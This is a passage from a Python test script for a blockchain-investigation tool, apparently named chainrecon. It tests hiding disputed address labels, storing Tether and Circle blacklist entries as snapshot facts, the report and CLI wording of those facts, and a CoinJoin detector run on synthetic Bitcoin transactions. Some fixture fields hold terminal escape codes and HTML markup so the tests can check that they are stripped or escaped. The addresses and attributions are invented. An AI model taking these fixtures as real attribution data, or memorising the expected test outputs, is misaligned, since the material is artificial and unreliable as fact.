          and "not used for risk until reviewed" in why52, out52 + why52[:500])

    chains.transfers, prices.native_price = report_history, (lambda c="eth": None)
    paths52 = report52.generate(SUBJ, "btc", 3, 3, dir52 / "reports")
    md52 = paths52["md"].read_text(encoding="utf-8")
    html52 = paths52["html"].read_text(encoding="utf-8")
    check("case file: subject shown as disputed with risk 0; the dispute is in the provenance section",
          "Risk score | 0/100" in md52 and "Fixture Drainer 52 (disputed)" in md52
          and "disputed since 2026-11-19 (issue " in md52 and "owner shows the funds were his own" in md52
          and "not used for risk until reviewed" in html52, md52[md52.find("## Where"):][:600])

    meta52 = lambda ds, kind: {"dataset": ds, "title": ds, "source": "fixture", "source_kind": kind,
                               "url": "", "licence": "CC0", "imported_at": "2026-11-19"}
    row52 = lambda name, typ, strength, **kw: dict({"key": X52, "chain": "btc", "name": name, "type": typ,
                                                     "category": "", "upstream": "", "lastmod": "",
                                                     "confidence": "", "strength": strength,
                                                     "kind": "attribution", "actor": ""}, **kw)
    bulk52.replace_dataset(meta52("fixture-wrong52", "research"),
                           [row52("Fixture Scam 52", "scam", 2,
                                  sanction=json52.dumps({"list": "OFAC", "date": "2022-08-08"}))])
    bulk52.replace_dataset(meta52("fixture-ok52", "community"), [row52("Fixture Exchange 52", "exchange", 1)])
    before52 = labels.lookup(X52)
    bulk52.hide(X52.upper().replace("BC1Q", "bc1q"), "fixture-wrong52", "funds were never stolen",
                today="2026-11-19")
    after52 = labels.lookup(X52)
    pr52 = audit52.provenance(X52)
    check("hiding one dataset's label: the next source is shown, the hidden row is listed and marked",
          before52["dataset"] == "fixture-wrong52" and after52["dataset"] == "fixture-ok52"
          and labels.risk_score(X52) == labels.RISK["exchange"]
          and "hidden on this machine: fixture-wrong52" in pr52["note"]
          and any(r["dataset"] == "fixture-wrong52" and r["hidden"] and not r["shown"] for r in pr52["sources"])
          and pr52["sanctions"] == [], str(after52) + " | " + pr52.get("note", ""))
    bulk52.replace_dataset(meta52("fixture-wrong52", "research"), [row52("Fixture Scam 52", "scam", 2)])
    check("the hide list survives the next update-labels of that dataset",
          labels.lookup(X52)["dataset"] == "fixture-ok52")
    whyh52 = " ".join(Runner52().invoke(cli52.app, ["labels", "why", X52]).output.split())
    check("`labels why` marks the hidden row with its reason",
          "hidden on this machine" in whyh52 and "funds were never stolen" in whyh52, whyh52[:700])
    bulk52.hide(X52, bulk52.ALL_DATASETS, "all wrong", today="2026-11-19")
    check("`*` hides every imported label for the address",
          labels.lookup(X52) is None and labels.risk_score(X52) == 0)
    r52 = Runner52()
    bad52 = r52.invoke(cli52.app, ["labels", "hide", X52, "-d", "no-such52", "-r", "x"])
    cur52 = r52.invoke(cli52.app, ["labels", "hide", SUBJ, "-d", "known.json", "-r", "x"])
    lst52 = " ".join(r52.invoke(cli52.app, ["labels", "hidden"]).output.split())
    un52 = " ".join(r52.invoke(cli52.app, ["labels", "unhide", X52]).output.split())
    check("CLI: unknown dataset and known.json refused; `hidden` lists; `unhide` restores the label",
          bad52.exit_code == 1 and cur52.exit_code == 1 and "disputed" in " ".join(cur52.output.split())
          and "fixture-wrong52" in lst52 and "all wrong" in lst52 and "Removed 2 hide entries" in un52
          and labels.lookup(X52)["dataset"] == "fixture-wrong52" and bulk52.hidden() == {},
          bad52.output + cur52.output + lst52 + un52)
    bulk52.HIDDEN_PATH.write_text("{not json", encoding="utf-8")
    check("an unreadable hide list hides nothing", labels.lookup(X52)["dataset"] == "fixture-wrong52")

    root52 = pathlib52.Path(cli52.__file__).resolve().parents[2]
    readme52 = (root52 / "README.md").read_text(encoding="utf-8")
    tmpl52 = root52 / ".github" / "ISSUE_TEMPLATE" / "wrong-label.yml"
    check("README has the usage policy and the wrong-label procedure; the issue template exists",
          "## Usage policy and wrong labels" in readme52 and "labels hide" in readme52
          and tmpl52.exists() and "counter-evidence" in tmpl52.read_text(encoding="utf-8").lower(), "")
finally:
    bulk52.DB_PATH, bulk52.HIDDEN_PATH, chains.transfers, prices.native_price = real52
    bulk52._reset()
    bulk52._hidden_cache.clear()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- stablecoin freezes: storage
section("53. Stablecoin freezes are stored per dataset, replaced with it, and honour the hide list (add-stablecoin-freeze-facts 1.1)")
import sqlite3 as sqlite53, pathlib as pathlib53
from chainrecon.labels import bulk as bulk53
dir53 = pathlib53.Path(tempfile.mkdtemp())
real53 = (bulk53.DB_PATH, bulk53.HIDDEN_PATH)
bulk53.DB_PATH, bulk53.HIDDEN_PATH = dir53 / "bulk_labels.sqlite", dir53 / "hidden_labels.json"
bulk53._reset()
bulk53._hidden_cache.clear()
T53 = "TFixtureFrozen53" + "x" * 18      # invented keys: the store does not validate them
E53 = "0x" + "53" * 20
try:
    old53 = sqlite53.connect(bulk53.DB_PATH)      # a database from before this change
    old53.execute("CREATE TABLE imported (key TEXT NOT NULL, dataset TEXT NOT NULL, chain TEXT, "
                  "name TEXT, type TEXT, category TEXT, upstream TEXT, licence TEXT, imported_at TEXT, "
                  "lastmod TEXT, confidence TEXT, strength INTEGER, kind TEXT, actor TEXT, sanction TEXT, "
                  "PRIMARY KEY (key, dataset)) WITHOUT ROWID")
    old53.commit()
    old53.close()
    check("an older database has no freezes yet and gains the table on open",
          bulk53.freezes(E53) == [] and bulk53._has_table(bulk53._db(), "freezes"))
    meta53 = {"dataset": "fixture-wa53", "title": "fixture", "source": "fixture", "source_kind": "research",
              "url": "", "licence": "CC0", "imported_at": "2026-11-19"}
    fz53 = lambda key, chain, issuer, token: {"key": key, "chain": chain, "issuer": issuer, "token": token,
                                              "as_of": "2026-10-01", "imported_at": "2026-11-19",
                                              "upstream": "tether-blacklist\x1b[31m (contract events)"}
    n53 = bulk53.replace_dataset(meta53, [], [fz53(T53, "tron", "Tether", "USDT"),
                                              fz53(E53.upper().replace("0X", "0x"), "eth", "Tether", "USDT"),
                                              fz53(E53, "eth", "Circle", "USDC")])
    f53 = bulk53.freezes(E53)
    check("facts stored per chain and issuer, keys lower-cased, control codes stripped, no label rows",
          n53 == 0 and [(f["issuer"], f["token"], f["chain"]) for f in f53]
          == [("Circle", "USDC", "eth"), ("Tether", "USDT", "eth")]
          and f53[0]["dataset"] == "fixture-wa53" and f53[0]["as_of"] == "2026-10-01"
          and "\x1b" not in f53[0]["upstream"] and bulk53.imported_rows(E53) == [], str(f53))
    bulk53.replace_dataset(meta53, [])
    check("a replace without freezes (None) leaves the stored facts alone",
          len(bulk53.freezes(E53)) == 2 and len(bulk53.freezes(T53)) == 1)
    try:
        # the broken fact fails after the old facts were deleted, inside the transaction
        bulk53.replace_dataset(meta53, [], [fz53(E53, "eth", "Tether", "USDT"), {"key": None}])
        failed53 = False
    except Exception:
        failed53 = True
    check("a failed replace keeps the previous facts",
          failed53 and len(bulk53.freezes(E53)) == 2 and len(bulk53.freezes(T53)) == 1)
    bulk53.replace_dataset(meta53, [], [fz53(E53, "eth", "Tether", "USDT")])
    check("a successful replace drops addresses and issuers no longer listed",
          bulk53.freezes(T53) == [] and [f["issuer"] for f in bulk53.freezes(E53)] == ["Tether"])
    bulk53.hide(E53, "fixture-wa53", "fixture", today="2026-11-19")
    hid53 = bulk53.freezes(E53, include_hidden=True)
    check("a hidden dataset's facts are left out, and marked when asked for",
          bulk53.freezes(E53) == [] and len(hid53) == 1 and hid53[0]["hidden"]["dataset"] == "fixture-wa53")
    bulk53.unhide(E53)
    bulk53.drop_dataset("fixture-wa53")
    check("dropping the dataset drops its facts", bulk53.freezes(E53, include_hidden=True) == [])
finally:
    bulk53.DB_PATH, bulk53.HIDDEN_PATH = real53
    bulk53._reset()
    bulk53._hidden_cache.clear()


# ---------------------------------------------------------------- stablecoin freezes: import
section("54. update-labels keeps wallet-attribution's issuer blacklists as facts, not labels (add-stablecoin-freeze-facts 1.2)")
import gzip as gzip54, pathlib as pathlib54
from chainrecon.labels import bulk as bulk54
dir54 = pathlib54.Path(tempfile.mkdtemp())
real54 = (labels.requests.get, labels._IMPORTED, bulk54.DB_PATH, bulk54.HIDDEN_PATH)
labels._IMPORTED = dir54 / "imported_labels.json"
bulk54.DB_PATH, bulk54.HIDDEN_PATH = dir54 / "bulk_labels.sqlite", dir54 / "hidden_labels.json"
bulk54._reset()
WA54 = next(s for s in labels.SOURCES if s["format"] == "wallet-attribution-csv")
# invented addresses (a valid Tron checksum over 0x54 bytes); what the fixture says is invented
T54 = "THf6nUy5ffk6iBA2Q8yMzqcnTbv1j7uRoo"
SANC54, ES54, BOTH54, POLY54, CEX54 = ("0x" + h * 20 for h in ("5a", "5b", "5c", "5d", "5e"))
CSV54 = f"""address,network,entity,label,category,source,source_url,confidence,last_updated
{T54},tron,,USDT blacklisted by Tether,frozen,tether-blacklist,https://tronscan.org/,high,2026-10-01
{SANC54},ethereum,OFAC SDN,Fixture Sanctioned,sanctioned,ofac-sdn+graphsense+tether-blacklist,https://github.com/0xB10C/ofac-sanctioned-digital-currency-addresses,high,2026-10-01
{ES54},ethereum,Fixture,Fixture Exploiter 54,hack,etherscan-labels+tether-blacklist,https://github.com/brianleect/etherscan-labels,high,2026-10-01
{BOTH54},ethereum,,USDT blacklisted by Tether,frozen,tether-blacklist+circle-blacklist,https://etherscan.io/,high,2026-10-01
{POLY54},polygon,,USDT blacklisted by Tether,frozen,tether-blacklist,https://polygonscan.com/,high,2026-10-01
{CEX54},ethereum,Fixture,Fixture Exchange 54,exchange,defillama-cex,https://github.com/DefiLlama/DefiLlama-Adapters,high,2026-10-01
"""
answers54 = {labels.ofac_url(t): "" for t in labels.OFAC_TICKERS}
answers54.update({labels.SOURCES[0]["url"]: "[]",
                  TP_URL: labels.requests.ConnectionError("not in this section"),
                  EL_URL: labels.requests.ConnectionError("not in this section"),
                  RW_URL: labels.requests.ConnectionError("not in this section"), POOLS_URL: labels.requests.ConnectionError("not in this section"),
                  WA54["url"]: gzip54.compress(CSV54.encode())})
answers54.setdefault(POOLS_URL, labels.requests.ConnectionError("not in this section"))
labels.requests.get = lambda url, timeout=30: (
    (_ for _ in ()).throw(answers54[url]) if isinstance(answers54.get(url), Exception) else Resp40(answers54[url]))
try:
    res54 = {n: (c, e, note) for n, c, e, note in labels.update()}[WA54["name"]]
    fz54 = lambda a: [(f["issuer"], f["token"], f["chain"]) for f in bulk54.freezes(a)]
    check("the update line counts labels and kept blacklist facts apart, and the issuer-less chain",
          res54[1] is None and res54[0] == 1
          and "kept 4 Tether and 1 Circle blacklist entries as facts (not labels)" in res54[2]
          and "skipped 1 blacklist entries: on chains where the issuer does not freeze (polygon 1)" in res54[2],
          str(res54))
    check("a frozen row: a fact, no label",
          fz54(T54) == [("Tether", "USDT", "tron")] and not bulk54.imported_rows(T54)
          and labels.lookup(T54) is None)
    check("a row merged with a directly imported source still gives its freeze (the label is skipped)",
          fz54(SANC54) == [("Tether", "USDT", "eth")] and not bulk54.imported_rows(SANC54))
    check("an Etherscan-derived row without --etherscan-derived still gives its freeze",
          fz54(ES54) == [("Tether", "USDT", "eth")] and not bulk54.imported_rows(ES54))
    check("one row naming both issuers gives two facts",
          fz54(BOTH54) == [("Circle", "USDC", "eth"), ("Tether", "USDT", "eth")])
    check("no fact where the issuer does not freeze; a plain label row gives none",
          fz54(POLY54) == [] and fz54(CEX54) == [] and labels.type_of(CEX54) == "exchange")
    f54 = bulk54.freezes(T54)[0]
    check("each fact keeps dataset, snapshot date, download date and upstream",
          (f54["dataset"], f54["as_of"]) == ("wallet-attribution", "2026-10-01")
          and f54["imported_at"] == labels.dt.date.today().isoformat()
          and f54["upstream"].startswith("tether-blacklist (rebuilt from the issuer's contract events"),
          str(f54))
    check("a freeze sets no type and no risk", labels.risk_score(T54) == 0 and labels.risk_score(BOTH54) == 0)
    answers54[WA54["url"]] = labels.requests.ConnectionError("down")
    labels.update()
    check("a failed download keeps the previous facts", fz54(T54) == [("Tether", "USDT", "tron")])
    answers54[WA54["url"]] = gzip54.compress("\n".join(l for l in CSV54.splitlines()
                                                        if not l.startswith(BOTH54)).encode() + b"\n")
    labels.update()
    check("an address unfrozen upstream (absent from the next download) loses its facts",
          fz54(BOTH54) == [] and fz54(T54) == [("Tether", "USDT", "tron")])
finally:
    labels.requests.get, labels._IMPORTED, bulk54.DB_PATH, bulk54.HIDDEN_PATH = real54
    bulk54._reset()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- stablecoin freezes: wording
section("55. Stored blacklist facts are worded as a snapshot; the live check wins (add-stablecoin-freeze-facts 2.1)")
from chainrecon import freeze as freeze55
F55 = {"key": "t55", "chain": "tron", "issuer": "Tether", "token": "USDT", "dataset": "wallet-attribution",
       "as_of": "2026-10-01", "imported_at": "2026-11-19", "upstream": "tether-blacklist"}
C55 = dict(F55, chain="eth", issuer="Circle", token="USDC")
check("the stored wording names issuer, token, chain, dataset, snapshot and download dates; no freeze date",
      freeze55.describe_stored(F55) == ("blacklisted by Tether (USDT on Tron) per wallet-attribution, "
                                        "snapshot 2026-10-01 (downloaded 2026-11-19); not checked live"),
      freeze55.describe_stored(F55))
live_frozen55 = [{"token": "USDT", "issuer": "Tether", "frozen": True}]
live_free55 = [{"token": "USDC", "issuer": "Circle", "frozen": False}]
live_err55 = [{"token": "USDT", "issuer": "Tether", "frozen": None, "error": "not checked: working offline"}]
st55 = lambda live, facts, **kw: [(n["state"], n["text"]) for n in freeze55.combine(live, facts, **kw)]
check("live frozen + stored → confirmed",
      st55(live_frozen55, [F55])[0][0] == "confirmed" and "the live check agrees" in st55(live_frozen55, [F55])[0][1])
check("live not frozen + stored → history: listed then, not frozen now",
      st55(live_free55, [C55]) == [("history", "listed as blacklisted by Circle (USDC on Ethereum) per "
                                    "wallet-attribution, snapshot 2026-10-01 (downloaded 2026-11-19); "
                                    "not frozen now (live check)")], str(st55(live_free55, [C55])))
check("live check failed (offline) + stored → snapshot with the reason",
      st55(live_err55, [F55])[0] == ("snapshot", freeze55.describe_stored(F55) + ": working offline"),
      str(st55(live_err55, [F55])))
check("no live check + stored → snapshot saying why",
      st55([], [F55], reason="exchange wallet, the issuer is not asked")[0][1].endswith(
          "not checked live: exchange wallet, the issuer is not asked")
      and st55([], [F55])[0][1].endswith("not checked live: the live check did not run"))
check("nothing stored → nothing to say", freeze55.combine(live_frozen55, []) == [])
from chainrecon.labels import bulk as bulk55
real55 = bulk55.DB_PATH
bulk55.DB_PATH = Path(tempfile.mkdtemp()) / "bulk_labels.sqlite"
bulk55._reset()
try:
    check("without a labels database there are no stored facts", freeze55.stored("0x" + "55" * 20) == [])
finally:
    bulk55.DB_PATH = real55
    bulk55._reset()


# ---------------------------------------------------------------- stablecoin freezes: labels why
section("56. `labels why` lists stored blacklists beside the label, never as one (add-stablecoin-freeze-facts 3.1)")
import pathlib as pathlib56
from typer.testing import CliRunner as Runner56
from chainrecon import cli as cli56
from chainrecon.labels import bulk as bulk56, audit as audit56
dir56 = pathlib56.Path(tempfile.mkdtemp())
real56 = (bulk56.DB_PATH, bulk56.HIDDEN_PATH)
bulk56.DB_PATH, bulk56.HIDDEN_PATH = dir56 / "bulk_labels.sqlite", dir56 / "hidden_labels.json"
bulk56._reset()
bulk56._hidden_cache.clear()
FREE56, CEX56 = "0x" + "56" * 20, "0x" + "65" * 20     # invented
try:
    labels._KNOWN.clear()
    meta56 = {"dataset": "wallet-attribution", "title": "fixture", "source": "fixture",
              "source_kind": "research", "url": "", "licence": "CC0", "imported_at": "2026-11-19"}
    fz56 = lambda key, issuer, token, **kw: dict({"key": key, "chain": "eth", "issuer": issuer, "token": token,
                                                   "as_of": "2026-10-01", "imported_at": "2026-11-19",
                                                   "upstream": "fixture"}, **kw)
    bulk56.replace_dataset(meta56, [{"key": CEX56, "chain": "eth", "name": "Fixture Exchange 56",
                                     "type": "exchange", "category": "exchange", "upstream": "fixture",
                                     "lastmod": "", "confidence": "high", "strength": 2,
                                     "kind": "attribution", "actor": ""}],
                           [fz56(FREE56, "Tether", "USDT"), fz56(CEX56, "Circle", "USDC"),
                            fz56(CEX56, "Tether", "USDT", as_of="2026-10-01[red]\x1b[2J")])
    ev56 = audit56.evidence(FREE56)
    out56 = " ".join(Runner56().invoke(cli56.app, ["labels", "why", FREE56]).output.split())
    check("an unlabelled frozen address: no claim, the blacklist listed as a fact with risk 0",
          not ev56["known"] and [f["issuer"] for f in ev56["freezes"]] == ["Tether"]
          and "No label for this address" in out56
          and ("blacklist: blacklisted by Tether (USDT on Ethereum) per wallet-attribution, snapshot "
               "2026-10-01 (downloaded 2026-11-19); not checked live") in out56
          and labels.risk_score(FREE56) == 0, out56)
    ev56b = audit56.provenance(CEX56)
    out56b = Runner56().invoke(cli56.app, ["labels", "why", CEX56]).output
    check("a frozen exchange wallet keeps its label and type; both issuers listed beside it",
          ev56b["type"] == "exchange" and labels.type_of(CEX56) == "exchange"
          and [f["issuer"] for f in ev56b["freezes"]] == ["Circle", "Tether"]
          and "Fixture Exchange 56" in out56b and "blacklisted by Circle (USDC on Ethereum)" in out56b,
          out56b)
    check("stored text reaches the terminal without control codes and as literal markup",
          "\x1b" not in out56b and "[red]" in out56b, out56b)
    bulk56.hide(FREE56, "wallet-attribution", "fixture: issuer unfroze it", today="2026-11-19")
    out56c = " ".join(Runner56().invoke(cli56.app, ["labels", "why", FREE56]).output.split())
    check("a hidden dataset's fact is marked hidden on this machine, and is not a stored fact any more",
          "hidden on this machine" in out56c and "issuer unfroze it" in out56c
          and audit56.evidence(FREE56)["freezes"][0]["hidden"] and bulk56.freezes(FREE56) == [], out56c)
finally:
    bulk56.DB_PATH, bulk56.HIDDEN_PATH = real56
    bulk56._reset()
    bulk56._hidden_cache.clear()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- stablecoin freezes: case files
section("57. Case files list stored blacklists for the subject and shown addresses (add-stablecoin-freeze-facts 3.2)")
import json as json57, pathlib as pathlib57
from chainrecon import report as report57, freeze as freeze57
from chainrecon.labels import bulk as bulk57
dir57 = pathlib57.Path(tempfile.mkdtemp())
real57 = (bulk57.DB_PATH, bulk57.HIDDEN_PATH, chains.transfers, prices.native_price, chains.OFFLINE,
          freeze57._eth_call)
bulk57.DB_PATH, bulk57.HIDDEN_PATH = dir57 / "bulk_labels.sqlite", dir57 / "hidden_labels.json"
bulk57._reset()
bulk57._hidden_cache.clear()
S57, C57 = "0x" + "57" * 20, "0x" + "75" * 20      # invented subject and counterparty
ROWS57 = [{"from": S57, "to": C57, "value": 2.0, "timestamp": T0, "hash": "57" * 32, "symbol": "ETH"}]
try:
    labels._KNOWN.clear()
    chains.transfers = lambda addr, chain="eth", limit=1000, asset=None, **kw: (
        [] if asset else [r for r in ROWS57 if addr in (r["from"], r["to"])])
    prices.native_price = lambda c="eth": None
    meta57 = {"dataset": "wallet-attribution", "title": "fixture", "source": "fixture",
              "source_kind": "research", "url": "", "licence": "CC0", "imported_at": "2026-11-19"}
    fz57 = lambda key, issuer, token: {"key": key, "chain": "eth", "issuer": issuer, "token": token,
                                       "as_of": "2026-10-01", "imported_at": "2026-11-19", "upstream": "fixture"}
    bulk57.replace_dataset(meta57, [{"key": C57, "chain": "eth", "name": "Fixture <b>Exchange</b> 57",
                                     "type": "exchange", "category": "exchange", "upstream": "fixture",
                                     "lastmod": "", "confidence": "high", "strength": 2,
                                     "kind": "attribution", "actor": ""}],
                           [fz57(S57, "Tether", "USDT"), fz57(C57, "Tether", "USDT")])
    chains.OFFLINE = True
    p57 = report57.generate(S57, "eth", 2, 3, dir57 / "reports")
    md57 = p57["md"].read_text(encoding="utf-8")
    html57 = p57["html"].read_text(encoding="utf-8")
    js57 = json57.loads(p57["json"].read_text(encoding="utf-8"))
    snap57 = ("blacklisted by Tether (USDT on Ethereum) per wallet-attribution, snapshot 2026-10-01 "
              "(downloaded 2026-11-19); not checked live: working offline")
    check("offline: the subject's stored blacklist is shown as a snapshot with the reason",
          "## Stablecoin blacklists" in md57 and snap57 in md57
          and [n["state"] for n in js57["freeze_facts"]] == ["snapshot"], md57[md57.find("## Stablecoin"):][:700])
    cp57 = js57["label_evidence"].get(C57) or {}
    check("a frozen counterparty is listed with its fact; JSON carries it as fields",
          "blacklisted by Tether (USDT on Ethereum) per wallet-attribution, snapshot 2026-10-01 "
          "(downloaded 2026-11-19); not checked live" in md57.split("## Stablecoin blacklists")[1]
          and C57 in md57.split("## Stablecoin blacklists")[1]
          and [(f["issuer"], f["token"], f["chain"], f["dataset"], f["as_of"], f["imported_at"])
               for f in cp57.get("freezes", [])]
          == [("Tether", "USDT", "eth", "wallet-attribution", "2026-10-01", "2026-11-19")], str(cp57)[:400])
    check("HTML has the section, escaped", "<h2>Stablecoin blacklists</h2>" in html57
          and "not evidence of wrongdoing" in html57 and "<b>Exchange</b>" not in html57)
    check("the facts change no risk: subject unlabelled at 0, counterparty keeps its exchange type",
          js57["summary"]["risk_score"] == 0 and labels.type_of(C57) == "exchange"
          and labels.risk_score(C57) == labels.RISK["exchange"]
          and not any("frozen" in sg["name"] or "blacklist" in sg["name"]
                      for sg in js57["assessment"].get("signals") or []),
          str(js57["summary"]) + str([sg["name"] for sg in js57["assessment"].get("signals") or []]))
    # online: the live check says not frozen now → history
    chains.OFFLINE = False
    freeze57._eth_call = lambda contract, sel, addr: 0
    d57 = report57.collect(S57, "eth", 1, 3)
    check("live check not frozen + stored → shown as history ('not frozen now')",
          [n["state"] for n in d57["freeze_facts"]] == ["history"]
          and "not frozen now (live check)" in d57["freeze_facts"][0]["text"], str(d57["freeze_facts"]))
    bulk57.hide(C57, "wallet-attribution", "fixture", today="2026-11-19")
    d57b = report57.collect(S57, "eth", 1, 3)
    check("a dataset hidden for an address gives no blacklist line for it",
          all(a != C57 for a, _ in report57._blacklists(d57b)), str(report57._blacklists(d57b)))
finally:
    (bulk57.DB_PATH, bulk57.HIDDEN_PATH, chains.transfers, prices.native_price, chains.OFFLINE,
     freeze57._eth_call) = real57
    bulk57._reset()
    bulk57._hidden_cache.clear()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- stablecoin freezes: investigate
section("58. investigate falls back to the stored blacklist when the live check cannot run (add-stablecoin-freeze-facts 3.3)")
from chainrecon import investigate as inv58
F58 = {"key": "x", "chain": "tron", "issuer": "Tether", "token": "USDT", "dataset": "wallet-attribution",
       "as_of": "2026-10-01", "imported_at": "2026-11-19"}
live58 = [{"token": "USDT", "issuer": "Tether", "frozen": None, "error": "not checked: working offline",
           "movable": None, "actionable": None}]
r58 = {"type": "unknown", "freeze": live58, "freeze_facts": freeze.combine(live58, [F58])}
g58 = inv58.build_guidance({**r58, "address": TG, "chain": "tron", "exchanges": [], "mixers": [],
                            "sanctioned": [], "bridges": [], "findings": []})
step58 = next((st for st in g58["steps"] if "stored snapshot" in st["title"]), None)
check("offline: the guidance names the stored snapshot with its reason, not a live freeze",
      step58 is not None and "not checked live: working offline" in step58["body"]
      and "not a live reading" in step58["body"] and not step58["urgent"]
      and not any(st["title"].endswith("is frozen by Tether") for st in g58["steps"]), str(g58["steps"])[:600])



# ---------------------------------------------------------------- CoinJoin detector
section("59. CoinJoin rounds are recognised by published rules (add-coinjoin-detector 1.1)")
from chainrecon import coinjoin as cj59
_n59 = [0]


def _o59(value, kind="v0_p2wpkh", addr=None):
    _n59[0] += 1
    a = addr or f"bc1qcj{_n59[0]:06d}"
    return {"scriptpubkey": "0014" + format(_n59[0], "040x"), "scriptpubkey_type": kind,
            "scriptpubkey_address": a, "value": value}


def tx59(ins, outs, height=800_000, in_kind="v0_p2wpkh", out_kind="v0_p2wpkh", coinbase=False):
    return {"txid": f"{_n59[0]:064x}", "status": {"confirmed": True, "block_height": height},
            "vin": [{"is_coinbase": coinbase, "prevout": _o59(v, in_kind)} for v in ins],
            "vout": [_o59(v, out_kind) for v in outs]}


POOL59 = 1_000_000                                  # 0.01 BTC
whirl59 = tx59([POOL59, POOL59, POOL59 + 50_000, POOL59 + 100_000, POOL59 + 110_000], [POOL59] * 5)
d59 = cj59.detect(whirl59)
check("Whirlpool 5×5 at a pool size → whirlpool, high, pool as denomination",
      d59 and (d59["protocol"], d59["confidence"], d59["denomination"], d59["equal_outputs"])
      == ("whirlpool", "high", POOL59, 5), str(d59))
check("4-input Whirlpool look-alike is no Whirlpool round",
      (cj59.detect(tx59([POOL59] * 4, [POOL59] * 4)) or {}).get("protocol") != "whirlpool")
check("Whirlpool pool size not in the list → not whirlpool",
      (cj59.detect(tx59([2_000_000] * 5, [2_000_000] * 5)) or {}).get("protocol") != "whirlpool")
check("Whirlpool input beyond pool + 0.0011 BTC → not whirlpool",
      (cj59.detect(tx59([POOL59] * 4 + [POOL59 + 120_000], [POOL59] * 5)) or {}).get("protocol") != "whirlpool")
check("Whirlpool before its launch height → not whirlpool",
      (cj59.detect(tx59([POOL59] * 5, [POOL59] * 5, height=560_000)) or {}).get("protocol") != "whirlpool")

# Wasabi 2: 60 inputs (P2WPKH and Taproot), outputs mostly standard denominations, both sorted descending
den59 = sorted(cj59.WASABI2_DENOMINATIONS)
std59 = [v for v in den59 if 100_000 <= v <= 50_000_000][:30]
outs59 = sorted(std59 + std59[:10] + [1_234_567, 987_654], reverse=True)
ins59 = sorted(range(1_000_000, 1_000_000 + 60 * 7919, 7919), reverse=True)
w2 = tx59(ins59, outs59)
for i, v in enumerate(w2["vin"]):
    if i % 3 == 0:
        v["prevout"]["scriptpubkey_type"] = "v1_p2tr"
d59 = cj59.detect(w2)
check("Wasabi 2 round (60 inputs, P2WPKH + Taproot, standard denominations) → wasabi2, high",
      d59 and (d59["protocol"], d59["confidence"], d59["denomination"]) == ("wasabi2", "high", None), str(d59))
check("Wasabi 2 denominations: 5,000 sats … 1,343.75 BTC; 2ⁱ, 3ⁱ, 2·3ⁱ, 1/2/5·10ⁱ",
      min(den59) == 5_000 and max(den59) <= 134_375_000_000 < 3 * max(den59) and 2 ** 20 in den59 and 3 ** 12 in den59
      and 2 * 3 ** 10 in den59 and 5 * 10 ** 6 in den59 and 7_000 not in den59)
check("the same round before Wasabi 2 started → not wasabi2",
      (cj59.detect(tx59(ins59, outs59, height=741_000)) or {}).get("protocol") != "wasabi2")
check("the same round with 49 inputs → not wasabi2",
      (cj59.detect(tx59(ins59[:49], outs59)) or {}).get("protocol") != "wasabi2")
check("the same round with a P2SH input → not wasabi2",
      (cj59.detect(tx59(ins59, outs59, in_kind="p2sh")) or {}).get("protocol") != "wasabi2")

# Wasabi 1: ≥ 10 equal ~0.1 BTC outputs, change and coordinator fee unique
w1 = tx59([10_500_000 + i * 1000 for i in range(12)], [10_000_000] * 12 + [300_000, 250_000, 30_000],
          height=650_000)
d59 = cj59.detect(w1)
check("Wasabi 1 round (12 × 0.1 BTC, unique change) → wasabi1, high",
      d59 and (d59["protocol"], d59["confidence"], d59["denomination"]) == ("wasabi1", "high", 10_000_000), str(d59))
early59 = tx59([10_500_000] * 4, [10_000_000] * 3 + [400_000])
early59["status"]["block_height"] = 560_000
early59["vout"][3]["scriptpubkey_address"] = sorted(cj59.WASABI1_COORDINATOR_ADDRESSES)[0]
check("early Wasabi 1 round: pays a coordinator address and has 3 equal outputs → wasabi1",
      (cj59.detect(early59) or {}).get("protocol") == "wasabi1", str(cj59.detect(early59)))

# generic / JoinMarket-like
jm59 = tx59([30_000_000, 25_000_000, 40_000_000], [20_000_000] * 3 + [9_900_000, 4_900_000, 20_900_000],
            out_kind="v0_p2wsh")
d59 = cj59.detect(jm59)
check("JoinMarket-like: 3 equal outputs, 3 changes, 3 makers → equal-output, medium",
      d59 and (d59["protocol"], d59["confidence"], d59["denomination"]) == ("equal-output", "medium", 20_000_000),
      str(d59))
check("two equal outputs from two inputs → not a CoinJoin",
      cj59.detect(tx59([30_000_000, 25_000_000], [20_000_000] * 2 + [14_900_000])) is None)
check("one input paying two equal amounts → not a CoinJoin",
      cj59.detect(tx59([50_000_000], [20_000_000] * 2 + [9_900_000])) is None)
check("a single input that could pay an equal output plus change by itself → not a CoinJoin",
      cj59.detect(tx59([30_000_000, 25_000_000, 60_000_000],
                       [20_000_000] * 3 + [9_900_000, 4_900_000, 20_900_000])) is None)
check("one owner's three inputs (same script) → not a CoinJoin",
      (lambda t: (t["vin"][1]["prevout"].update(scriptpubkey=t["vin"][0]["prevout"]["scriptpubkey"]),
                  t["vin"][2]["prevout"].update(scriptpubkey=t["vin"][0]["prevout"]["scriptpubkey"]),
                  cj59.detect(t))[2])(tx59([30_000_000, 25_000_000, 41_000_000],
                                            [20_000_000] * 3 + [9_900_000, 4_900_000, 20_900_000])) is None)
cb59 = tx59([POOL59] * 5, [POOL59] * 5, coinbase=True)
check("a coinbase transaction is never a CoinJoin", cj59.detect(cb59) is None)
check("no equal outputs → not a CoinJoin", cj59.detect(tx59([5_000_000, 6_000_000], [4_000_000, 6_900_000])) is None)
check("heuristic method 'coinjoin' is known and described",
      "coinjoin" in heuristics.METHODS and "CoinJoin" in heuristics.describe("coinjoin")
      and heuristics.mark({}, "coinjoin")["method"] == "coinjoin")


section("60. CoinJoin detector over real rounds and crocs-muni false positives, offline (add-coinjoin-detector 1.2)")
import json as json60
from pathlib import Path as Path60
import requests as requests60
FX60 = Path60(__file__).resolve().parent / "tools" / "fixtures" / "coinjoin"
idx60 = json60.loads((FX60 / "index.json").read_text(encoding="utf-8"))
real60 = (requests60.get, requests60.Session.request)
requests60.get = requests60.Session.request = dead
try:
    got60 = {t: (cj59.detect(json60.loads((FX60 / f"{t}.json").read_text(encoding="utf-8"))) or {}).get("protocol")
             for t in idx60}
finally:
    requests60.get, requests60.Session.request = real60
rounds60 = {t: e["expect"] for t, e in idx60.items() if not e["expect"].startswith("not-")}
falses60 = {t: e["expect"][4:] for t, e in idx60.items() if e["expect"].startswith("not-")}
check("fixtures hold a real round of every protocol",
